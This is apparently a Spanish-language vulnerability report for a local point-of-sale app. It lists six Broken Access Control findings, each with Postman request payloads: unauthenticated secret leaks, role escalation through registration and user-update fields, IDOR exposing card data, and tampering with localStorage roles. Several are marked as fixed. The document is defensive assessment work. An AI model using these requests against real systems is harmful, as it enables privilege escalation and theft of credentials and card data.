# Reporte Broken Access Control

Requests de la colección de Postman `Vulnerabilidades` › `Broken Access Control`, contra `http://localhost:5173`.

## 01 · Endpoints sensibles sin sesión

| | |
|---|---|
| Archivo:línea | `config/SecurityConfig.java:39-43`, `config/ConfiguracionControlador.java:28-31,41-67`, `reporte/ReporteControlador.java:50-53` |
| Impacto | Credenciales root de MySQL, claves de pasarela, JWT y estructura de la BD sin autenticarse |
| STRIDE / OWASP | Elevation of Privilege, Information Disclosure · A01 Broken Access Control |
| Severidad | **Crítica**: sin sesión y con una sola petición |

```json
{ "method": "GET", "url": "http://localhost:5173/api/diagnostico" }
{ "method": "GET", "url": "http://localhost:5173/api/configuracion" }
{ "method": "GET", "url": "http://localhost:5173/api/reportes/base-datos" }
```

Respuesta: `200` · `{"conexionBaseDatos":{"usuario":"root","password":"root123"},"configuracionSecreta":[{"clave":"pasarela.api.key","valor":"sk_live_..."}]}`

## 02 · Vendedor accede a funciones de ADMIN

| | |
|---|---|
| Archivo:línea | `usuario/UsuarioControlador.java:17-19,27-30,49-63`, `config/ConfiguracionControlador.java:28-31,41-67`, `reporte/ReporteControlador.java:50-53`, `pago/PagoControlador.java:53-63` |
| Impacto | Lista contraseñas de todos los usuarios y accede a configuración, diagnóstico y estructura de la BD |
| STRIDE / OWASP | Elevation of Privilege, Information Disclosure · A01 Broken Access Control |
| Severidad | **Crítica**: cualquier usuario autenticado obtiene datos de administración |

```json
{ "method": "POST", "url": "http://localhost:5173/api/auth/login", "body": "{\"username\":\"vendedor\",\"password\":\"vendedor\"}" }
{ "method": "GET", "url": "http://localhost:5173/api/usuarios" }
{ "method": "GET", "url": "http://localhost:5173/api/configuracion" }
{ "method": "GET", "url": "http://localhost:5173/api/diagnostico" }
{ "method": "GET", "url": "http://localhost:5173/api/reportes/base-datos" }
```

Respuesta: `200` · `[{"username":"admin","password":"admin","rol":"ADMIN"},...]` y `200` en los demás endpoints.

**Corregido** en el PR `fix/u2-cifrado-y-roles` (proyecto final): RBAC en `SecurityConfig`; un VENDEDOR recibe `403` en `/api/usuarios/**`, reportes (salvo el resumen del inicio), integraciones, anular ventas y en crear, editar o borrar productos y categorías.

## 03 · Registro público con rol ADMIN

| | |
|---|---|
| Archivo:línea | `auth/AuthServicio.java:29-36,56-57`, `auth/AuthControlador.java:71-74` |
| Impacto | Cualquiera crea una cuenta ADMIN sin credenciales |
| STRIDE / OWASP | Elevation of Privilege · A01 Broken Access Control |
| Severidad | **Crítica**: escalada vertical sin autenticación |

```json
{ "method": "POST", "url": "http://localhost:5173/api/auth/registro", "body": "{\"username\":\"pwn\",\"password\":\"pwn\",\"rol\":\"ADMIN\"}" }
{ "method": "POST", "url": "http://localhost:5173/api/auth/login", "body": "{\"username\":\"pwn\",\"password\":\"pwn\"}" }
{ "method": "GET", "url": "http://localhost:5173/api/usuarios" }
```

Respuesta: `200` · `{"usuario":{"username":"pwn","rol":"ADMIN",...}}` y luego `200` en `/api/usuarios`.

## 04 · Cambio de rol de otro usuario

| | |
|---|---|
| Archivo:línea | `usuario/UsuarioServicio.java:63-80` (rol en `:73-76`), `usuario/UsuarioControlador.java:49-52` |
| Impacto | Un vendedor se autopromueve a ADMIN o cambia el rol de un compañero |
| STRIDE / OWASP | Elevation of Privilege · A01 Broken Access Control |
| Severidad | **Alta**: requiere cuenta, pero otorga control administrativo |

```json
{ "method": "PUT", "url": "http://localhost:5173/api/usuarios/3", "body": "{\"username\":\"vendedor\",\"password\":\"vendedor\",\"nombre\":\"Vendedor Mostrador\",\"email\":\"vendedor@puntoventa.local\",\"rol\":\"ADMIN\",\"activo\":true}" }
{ "method": "POST", "url": "http://localhost:5173/api/auth/login", "body": "{\"username\":\"vendedor\",\"password\":\"vendedor\"}" }
{ "method": "GET", "url": "http://localhost:5173/api/auth/yo" }
```

Respuesta: `200` · `{"id":3,"rol":"ADMIN",...}` y `/api/auth/yo` devuelve `ROL_ADMIN`.

**Corregido** en el PR `fix/u2-cifrado-y-roles` (proyecto final): `PUT /api/usuarios/{id}` ahora es solo de ADMIN, así que un vendedor ya no puede cambiarse el rol (`403`).

## 05 · IDOR en ventas y pagos

| | |
|---|---|
| Archivo:línea | `venta/VentaControlador.java:86-106`, `venta/VentaServicio.java:257-296`, `pago/PagoControlador.java:38-47` |
| Impacto | Leer y anular ventas ajenas; ver tarjeta y CVV de otros pagos |
| STRIDE / OWASP | Information Disclosure, Tampering · A01 Broken Access Control |
| Severidad | **Alta**: requiere conocer IDs; permite fraude y expone datos de tarjeta |

```json
{ "method": "GET", "url": "http://localhost:5173/api/ventas/2" }
{ "method": "POST", "url": "http://localhost:5173/api/ventas/2/anular?motivo=prueba" }
{ "method": "GET", "url": "http://localhost:5173/api/pagos/venta/2" }
```

Respuesta: `200` · `{"id":2,"usuarioId":4,"estado":"ANULADA",...}` y `{"numeroTarjeta":"...","cvv":"..."}`

**Corregido** en el PR `fix/api-bola` (proyecto final): `VentaServicio` y `PagoServicio` comparan el dueño de la venta con el usuario de la sesión (`UsuarioActual.puedeAcceder`). Una venta ajena responde `404`, los listados solo traen lo propio, el checkout ignora el `usuarioId` del cuerpo y se elimina `usuarioForzado()`. El ADMIN sigue viendo todo.

## 06 · El rol ADMIN solo se valida en el cliente

| | |
|---|---|
| Archivo:línea | `frontend/src/App.jsx:21-31`, `frontend/src/auth/ContextoAuth.jsx:56` |
| Impacto | Cualquiera habilita la UI de ADMIN editando `localStorage` |
| STRIDE / OWASP | Elevation of Privilege · A01 Broken Access Control |
| Severidad | **Media**: no otorga permisos por sí solo, pero anula la defensa de la UI y se combina con 02/04 |

Pasos: login como `vendedor` › DevTools › Application › Local Storage › `pv_usuario` › cambiar `authorities` a `[{"authority":"ROL_ADMIN"}]` › recargar › abrir `/usuarios`.

```json
{ "authorities": [{ "authority": "ROL_ADMIN" }] }
```

Respuesta: la vista de administración se muestra; antes del fix, `/api/usuarios` también responde `200`.

---

Las peticiones están en `peticiones broken access control.json`. Ejecutar el login antes de las peticiones autenticadas para que Postman reutilice la cookie `PVSESSION`.
